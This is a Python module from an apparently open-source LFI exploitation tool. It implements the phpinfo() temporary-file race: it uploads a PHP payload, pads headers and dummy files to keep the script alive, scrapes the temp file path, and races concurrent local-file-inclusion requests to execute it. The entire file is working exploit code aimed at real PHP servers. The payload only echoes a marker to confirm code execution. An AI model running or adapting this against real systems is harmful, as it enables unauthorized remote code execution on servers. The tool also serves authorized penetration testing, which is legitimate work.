# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import re
import socket
import threading
from lib.techniques.base import BaseTechnique, Finding
from lib.target import ParsedURL
from lib.http_client import SSL_CONTEXT
from lib.logger import random_string


class RaceConditionTechnique(BaseTechnique):
    """Race condition attacks that leverage LFI for code execution.

    Requires ``--phpinfo`` to be set with the URL of a phpinfo() page.

    **phpinfo() temp file race**: upload a PHP payload to the phpinfo
    page; phpinfo reveals the temp file path in ``$_FILES``.  The
    target file is placed first in the multipart body so its
    ``tmp_name`` appears early in the response, then many dummy file
    uploads follow to keep the script alive while we race to include
    the temp file via LFI.
    """

    technique_id = 'RC'
    technique_name = 'race condition'

    DUMMY_FILES = 20
    DUMMY_SIZE = 100
    HEADER_PADDING = 4000
    MAX_ATTEMPTS = 1000
    LFI_THREADS = 5
    EXTRA_HEADERS = 0
    RACE_CONCURRENCY = 20

    def test(self, parts, injection_index, http_method, param_label=None):
        param_name = param_label or f'#{injection_index + 1}*'

        if not getattr(self.config, '_race_count_warned', False):
            self.config._race_count_warned = True
            self.logger.warning(
                "Under normal network conditions, the default "
                f"{self.config.race_count} attempts is usually sufficient. "
                "Use '--rc-count' to adjust the race condition attempt limit.")

        if not self.config.phpinfo:
            self.logger.warning(
                "RC (race condition) technique requires '--phpinfo' or "
                "'--phpinfo-req' to specify a phpinfo() page. Skipping RC.")
            return None

        if self.config.backend_app not in ('php', 'all'):
            return None

        if self.config.suffix_ext:
            self.logger.debug(
                "skipping RC: temp files have no extension, "
                f"include() appends '{self.config.suffix_ext}'")
            return None

        phpinfo_resp = self._fetch_phpinfo()
        if not phpinfo_resp:
            self.logger.warning(
                f"cannot access phpinfo URL '{self.config.phpinfo}', "
                f"skipping race condition tests")
            return None

        self.logger.info("phpinfo URL verified, starting race condition tests")

        msg = "testing phpinfo() LFI race condition"
        if not self._should_skip(msg):
            self.logger.info(msg)
            result = self._test_phpinfo_race(
                parts, injection_index, http_method, param_name)
            if result == 'Q':
                return 'Q'
            if isinstance(result, Finding):
                return result

        return None

    # ------------------------------------------------------------------
    # phpinfo race condition
    # ------------------------------------------------------------------
    def _test_phpinfo_race(self, parts, idx, http_method, param_name):
        cfg = self.config
        marker = random_string()
        php_code = f'<?php echo "{marker}"; ?>'

        parsed = ParsedURL(cfg.phpinfo)
        raw = cfg.phpinfo_req
        extra_post = raw.get('data', '') if raw else ''
        boundary = f'BTteaLFI{random_string()}'
        body = self._build_phpinfo_multipart(
            boundary, php_code, extra_post)
        body_bytes = body.encode()

        uri = parsed.uri
        query = parsed.query or ''
        if query:
            uri += '?' + query
        pad = 'A' * self.HEADER_PADDING

        cookie_line = f'PHPSESSID=bttealfi; pad={pad}'
        if raw and raw.get('cookie'):
            cookie_line = f'{raw["cookie"]}; {cookie_line}'
        elif cfg.target.cookie:
            cookie_line = f'{cfg.target.cookie}; {cookie_line}'

        extra_hdrs = ''
        if raw:
            for k, v in raw.get('headers', {}).items():
                lk = k.lower()
                if lk in ('content-type', 'content-length',
                           'host', 'cookie', 'connection'):
                    continue
                extra_hdrs += f"{k}: {v}\r\n"
        for i in range(self.EXTRA_HEADERS):
            extra_hdrs += f"X-Pad-{i}: {pad}\r\n"

        headers = (
            f"POST {uri}{'&' if query else '?'}pad={pad} HTTP/1.1\r\n"
            f"Host: {parsed.netloc}\r\n"
            f"Cookie: {cookie_line}\r\n"
            f"Accept: {pad}\r\n"
            f"Accept-Language: {pad}\r\n"
            f"User-Agent: {pad}\r\n"
            f"Pragma: {pad}\r\n"
            f"Referer: http://{parsed.netloc}/{pad}\r\n"
            f"Cache-Control: {pad}\r\n"
            f"Accept-Charset: {pad}\r\n"
            f"Accept-Encoding: {pad}\r\n"
            f"{extra_hdrs}"
            f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
            f"Content-Length: {len(body_bytes)}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )
        req_bytes = headers.encode() + body_bytes

        # Phase 1: calibrate — find the byte offset of tmp_name
        self.logger.debug("calibrating tmp_name offset in phpinfo response...")
        offset = self._calibrate_offset(parsed, req_bytes)
        if offset is None:
            self.logger.info(
                "could not find tmp_name in phpinfo response "
                "(file_uploads may be disabled)")
            return None
        self.logger.debug(f"tmp_name offset: {offset}")

        # Phase 2: race with concurrent phpinfo uploads.
        # Running multiple phpinfo uploads in parallel puts load on
        # the server, slowing down PHP output and widening the race
        # window.  LFI results are checked asynchronously.
        max_attempts = self.config.race_count
        concurrency = min(self.RACE_CONCURRENCY, max_attempts)
        found = threading.Event()
        read_only_flag = threading.Event()
        result_holder = [None]
        attempt_counter = [0]
        counter_lock = threading.Lock()

        def race_worker():
            while not found.is_set() and not read_only_flag.is_set():
                with counter_lock:
                    attempt_counter[0] += 1
                    num = attempt_counter[0]
                    if num > max_attempts:
                        return
                r = self._phpinfo_race_attempt(
                    parsed, req_bytes, offset, parts, idx,
                    http_method, param_name, marker, php_code,
                    read_only_flag=read_only_flag)
                if r == 'Q':
                    found.set()
                    result_holder[0] = 'Q'
                    return
                if isinstance(r, Finding):
                    result_holder[0] = r
                    found.set()
                    return

        progress_shown = [0]
        threads = []
        for _ in range(concurrency):
            t = threading.Thread(target=race_worker, daemon=True)
            t.start()
            threads.append(t)

        for t in threads:
            while t.is_alive():
                t.join(timeout=2)
                cur = attempt_counter[0]
                if cur - progress_shown[0] >= 50:
                    progress_shown[0] = cur
                    self.logger.debug(
                        f"phpinfo race: {cur}/{max_attempts} "
                        f"attempts...")
                if found.is_set():
                    break
            if found.is_set():
                break

        if isinstance(result_holder[0], Finding):
            won_at = attempt_counter[0]
            self.logger.info(
                f"{http_method} parameter '{param_name}' is vulnerable to "
                f"phpinfo() LFI race condition — remote code execution "
                f"achieved via temp file inclusion! "
                f"(won on attempt {won_at})", bold=True)
            return result_holder[0]
        if result_holder[0] == 'Q':
            return 'Q'
        if read_only_flag.is_set():
            self.logger.info(
                f"phpinfo race condition: target reads file "
                f"content but does not execute PHP code "
                f"(file_get_contents, not include)")
            return None

        self.logger.info(
            f"phpinfo race condition: failed to win the race "
            f"in {max_attempts} attempts")
        return None

    def _calibrate_offset(self, parsed, req_bytes):
        """Send one phpinfo request and find the byte offset of tmp_name."""
        try:
            conn = socket.create_connection(
                (parsed.domain, parsed.port),
                timeout=self.config.timeout)
            if parsed.protocol == 'https':
                conn = SSL_CONTEXT.wrap_socket(
                    conn, server_hostname=parsed.domain)
        except (OSError, socket.timeout):
            return None

        try:
            conn.sendall(req_bytes)
            data = b''
            while True:
                try:
                    chunk = conn.recv(8192)
                except (socket.timeout, OSError):
                    break
                if not chunk:
                    break
                data += chunk
        finally:
            conn.close()

        text = data.decode(errors='replace')
        pos = text.find('[tmp_name]')
        if pos == -1:
            pos = text.find('tmp_name</td>')
        if pos == -1:
            return None
        return pos

    def _phpinfo_race_attempt(self, parsed, req_bytes, offset,
                               parts, idx, http_method,
                               param_name, marker,
                               php_code='',
                               read_only_flag=None):
        cfg = self.config
        target = cfg.target.parsed_url

        # Pre-connect LFI sockets BEFORE sending the phpinfo request.
        # This eliminates TCP handshake latency from the race window.
        lfi_conns = []
        for _ in range(self.LFI_THREADS):
            try:
                s = socket.create_connection(
                    (target.domain, target.port),
                    timeout=cfg.timeout)
                if target.protocol == 'https':
                    s = SSL_CONTEXT.wrap_socket(
                        s, server_hostname=target.domain)
                lfi_conns.append(s)
            except (OSError, socket.timeout):
                pass

        if not lfi_conns:
            return None

        try:
            phpinfo_conn = socket.create_connection(
                (parsed.domain, parsed.port),
                timeout=cfg.timeout)
            # Tiny receive buffer creates TCP back-pressure: when we
            # stop reading, the server's send buffer fills quickly and
            # PHP blocks on write(), keeping the temp file alive.
            try:
                phpinfo_conn.setsockopt(
                    socket.SOL_SOCKET, socket.SO_RCVBUF, 1024)
            except OSError:
                pass
            if parsed.protocol == 'https':
                phpinfo_conn = SSL_CONTEXT.wrap_socket(
                    phpinfo_conn, server_hostname=parsed.domain)
        except (OSError, socket.timeout):
            for s in lfi_conns:
                s.close()
            return None

        try:
            phpinfo_conn.sendall(req_bytes)

            # Read exactly to offset + 512 to find tmp_name
            read_target = offset + 512
            data = b''
            while len(data) < read_target:
                try:
                    chunk = phpinfo_conn.recv(read_target - len(data))
                except (socket.timeout, OSError):
                    break
                if not chunk:
                    break
                data += chunk

            tmp_name = self._find_tmp_name(data)
            if not tmp_name:
                return None

            # Build the LFI HTTP request
            lfi_req = self._build_lfi_request(
                tmp_name, parts, idx, http_method)

            # Fire LFI on all pre-connected sockets simultaneously
            return self._fire_preconnected_lfi(
                lfi_conns, lfi_req, marker, php_code,
                http_method, param_name, self._last_lfi_target,
                read_only_flag=read_only_flag)
        except KeyboardInterrupt:
            return 'Q'
        finally:
            phpinfo_conn.close()
            for s in lfi_conns:
                try:
                    s.close()
                except OSError:
                    pass

    def _build_lfi_request(self, tmp_name, parts, idx, http_method):
        """Build the raw HTTP request for the LFI include.

        Returns ``(request_bytes, lfi_target)`` where *lfi_target*
        is the payload path with traversal applied (for display).
        """
        from lib.tamper import apply_tampers
        from lib.techniques.base import combine_injection

        cfg = self.config
        target = cfg.target.parsed_url
        if cfg.found_move:
            traversal = '../' * cfg.found_move
            lfi_target = traversal + tmp_name.lstrip('/')
        else:
            lfi_target = tmp_name
        self._last_lfi_target = lfi_target
        full_payload = cfg.prefix + lfi_target + cfg.suffix
        full_payload = apply_tampers(cfg.tamper_names, full_payload)
        test_case = combine_injection(full_payload, idx, parts)

        uri = target.uri
        base_query = target.query.replace('*', '') if target.query else ''

        cookie_hdr = ''
        if cfg.target.cookie:
            cookie_hdr = f"Cookie: {cfg.target.cookie}\r\n"

        if http_method == 'GET':
            if base_query:
                get_uri = f"{uri}?{base_query}&{test_case}"
            else:
                get_uri = f"{uri}?{test_case}"
            return (
                f"GET {get_uri} HTTP/1.1\r\n"
                f"Host: {target.netloc}\r\n"
                f"{cookie_hdr}"
                f"Connection: close\r\n"
                f"\r\n"
            ).encode()
        else:
            body = test_case.encode()
            req_uri = uri
            if base_query:
                req_uri = f"{uri}?{base_query}"
            return (
                f"POST {req_uri} HTTP/1.1\r\n"
                f"Host: {target.netloc}\r\n"
                f"{cookie_hdr}"
                f"Content-Type: application/x-www-form-urlencoded\r\n"
                f"Content-Length: {len(body)}\r\n"
                f"Connection: close\r\n"
                f"\r\n"
            ).encode() + body

    def _fire_preconnected_lfi(self, conns, lfi_req, marker,
                                php_code, http_method,
                                param_name, payload,
                                read_only_flag=None):
        """Send LFI request on pre-connected sockets and check results."""
        found = threading.Event()
        result_holder = [None]
        marker_b = marker.encode()
        php_tag_b = php_code.encode() if php_code else b''

        def worker(sock):
            if found.is_set():
                return
            try:
                sock.settimeout(3)
                sock.sendall(lfi_req)
                data = b''
                while len(data) < 65536:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    data += chunk
                    if marker_b in data:
                        if php_tag_b and php_tag_b in data:
                            if read_only_flag is not None:
                                read_only_flag.set()
                            return
                        result_holder[0] = Finding(
                            http_method=http_method,
                            param_name=param_name,
                            technique_type='phpinfo race condition',
                            payload=payload,
                            move=0,
                        )
                        found.set()
                        return
            except (OSError, socket.timeout):
                pass

        threads = []
        for sock in conns:
            t = threading.Thread(target=worker, args=(sock,),
                                 daemon=True)
            t.start()
            threads.append(t)
        for t in threads:
            t.join(timeout=5)

        return result_holder[0] if found.is_set() else None

    # ------------------------------------------------------------------
    # Parallel LFI helper
    # ------------------------------------------------------------------
    def _parallel_lfi(self, payload, parts, idx, http_method,
                      param_name, marker, thread_count, technique_type,
                      extra=None):
        """Fire *thread_count* LFI requests in parallel.

        Returns a Finding if any thread sees the marker, 'Q' on
        keyboard interrupt, or None on failure.
        """
        found = threading.Event()
        result_holder = [None]
        quit_flag = threading.Event()

        def lfi_worker():
            if found.is_set() or quit_flag.is_set():
                return
            try:
                resp, _ = self._inject_payload(
                    payload, idx, parts, http_method)
                if resp == 'Q':
                    quit_flag.set()
                    return
                if resp and resp != '' and marker in resp.body:
                    result_holder[0] = Finding(
                        http_method=http_method,
                        param_name=param_name,
                        technique_type=technique_type,
                        payload=payload,
                        move=0,
                        extra=extra,
                    )
                    found.set()
            except Exception:
                pass

        threads = []
        for _ in range(thread_count):
            t = threading.Thread(target=lfi_worker, daemon=True)
            t.start()
            threads.append(t)

        for t in threads:
            t.join(timeout=self.config.timeout + 2)

        if quit_flag.is_set():
            return 'Q'
        if found.is_set():
            return result_holder[0]
        return None

    # ------------------------------------------------------------------
    # Helpers
    # ------------------------------------------------------------------
    def _fetch_phpinfo(self):
        parsed = ParsedURL(self.config.phpinfo)
        raw = self.config.phpinfo_req

        if raw:
            method = raw['method']
            uri = parsed.uri
            if parsed.query:
                uri += '?' + parsed.query
            hdrs = f"{method} {uri} HTTP/1.1\r\n"
            hdrs += f"Host: {parsed.netloc}\r\n"
            if raw.get('cookie'):
                hdrs += f"Cookie: {raw['cookie']}\r\n"
            for k, v in raw.get('headers', {}).items():
                hdrs += f"{k}: {v}\r\n"
            body = raw.get('data', '')
            if body:
                hdrs += f"Content-Length: {len(body.encode())}\r\n"
                if 'Content-Type' not in raw.get('headers', {}):
                    hdrs += ("Content-Type: application/x-www-form-"
                             "urlencoded\r\n")
            hdrs += "Connection: close\r\n\r\n"
            req = hdrs + body
        else:
            uri = parsed.uri
            if parsed.query:
                uri += '?' + parsed.query
            req = (
                f"GET {uri} HTTP/1.1\r\n"
                f"Host: {parsed.netloc}\r\n"
                f"Connection: close\r\n"
                f"\r\n"
            )
        try:
            conn = socket.create_connection(
                (parsed.domain, parsed.port),
                timeout=self.config.timeout)
            if parsed.protocol == 'https':
                conn = SSL_CONTEXT.wrap_socket(
                    conn, server_hostname=parsed.domain)
            try:
                conn.sendall(req.encode())
                data = b''
                while True:
                    chunk = conn.recv(8192)
                    if not chunk:
                        break
                    data += chunk
            finally:
                conn.close()

            text = data.decode(errors='replace')
            if ('phpinfo()' in text or 'PHP Version' in text
                    or 'PHP License' in text):
                return text
            self.logger.debug(
                "response does not appear to be phpinfo output")
            return None
        except (OSError, socket.timeout):
            return None

    def _find_tmp_name(self, data):
        text = data.decode(errors='replace')
        # HTML table: <td ...>tmp_name </td><td ...>/tmp/phpXXXXXX </td>
        match = re.search(
            r'tmp_name\s*</td>\s*<td[^>]*>\s*(\S+)\s*</td>', text)
        if match:
            return match.group(1)
        # HTML entity format (phpinfo plain-text in HTML)
        match = re.search(
            r'\[tmp_name\]\s*=&gt;\s*(\S+)', text)
        if match:
            return match.group(1)
        # Plain text format
        match = re.search(
            r'\[tmp_name\]\s*=>\s*(\S+)', text)
        if match:
            return match.group(1)
        return None

    def _extract_phpinfo_value(self, phpinfo_text, directive):
        """Extract a PHP directive value from phpinfo HTML or text.

        phpinfo shows two columns: Local Value and Master Value.
        We prefer the Local Value (first match).
        """
        escaped = re.escape(directive)

        # HTML table format (Local Value is the first <td> after the
        # directive name cell):
        # <td class="e">directive </td><td class="v">value </td>
        match = re.search(
            escaped + r'\s*</td>\s*<td[^>]*>([^<]*)</td>',
            phpinfo_text)
        if match:
            val = match.group(1).strip()
            if val and val not in ('no value', ''):
                return val

        # Plain text format: directive => local_value => master_value
        match = re.search(
            escaped + r'\s+=>\s+(\S+)', phpinfo_text)
        if match:
            val = match.group(1).strip()
            if val and val not in ('no', 'no value'):
                return val

        return None

    def _build_phpinfo_multipart(self, boundary, php_code,
                                  extra_post_data=''):
        """Build multipart body for the phpinfo upload.

        The target PHP file is placed FIRST so its ``$_FILES`` entry
        (including ``tmp_name``) appears early in the phpinfo output.
        Many dummy file uploads follow — phpinfo has to render every
        ``$_FILES`` entry, which keeps the script executing (and the
        temp file alive) while we race to include it.

        If ``extra_post_data`` is given (URL-encoded form body from
        ``--phpinfo-req``), those fields are included as multipart
        form fields so the phpinfo page receives the POST parameters
        it needs to trigger.
        """
        parts = []

        if extra_post_data:
            from urllib.parse import parse_qsl
            for name, value in parse_qsl(extra_post_data,
                                          keep_blank_values=True):
                parts.append(
                    f'--{boundary}\r\n'
                    f'Content-Disposition: form-data; '
                    f'name="{name}"\r\n'
                    f'\r\n'
                    f'{value}\r\n'
                )

        # Target file — appears first in $_FILES output
        parts.append(
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; name="file"; '
            f'filename="payload.php"\r\n'
            f'Content-Type: application/octet-stream\r\n'
            f'\r\n'
            f'{php_code}\r\n'
        )

        # Dummy file uploads — phpinfo renders each one's name, type,
        # tmp_name, error, size in the $_FILES table, keeping the
        # script alive AFTER our target's tmp_name is already output.
        for i in range(self.DUMMY_FILES):
            junk = 'P' * self.DUMMY_SIZE
            parts.append(
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="pad_{i}"; '
                f'filename="pad_{i}.bin"\r\n'
                f'Content-Type: application/octet-stream\r\n'
                f'\r\n'
                f'{junk}\r\n'
            )

        parts.append(f'--{boundary}--\r\n')
        return ''.join(parts)

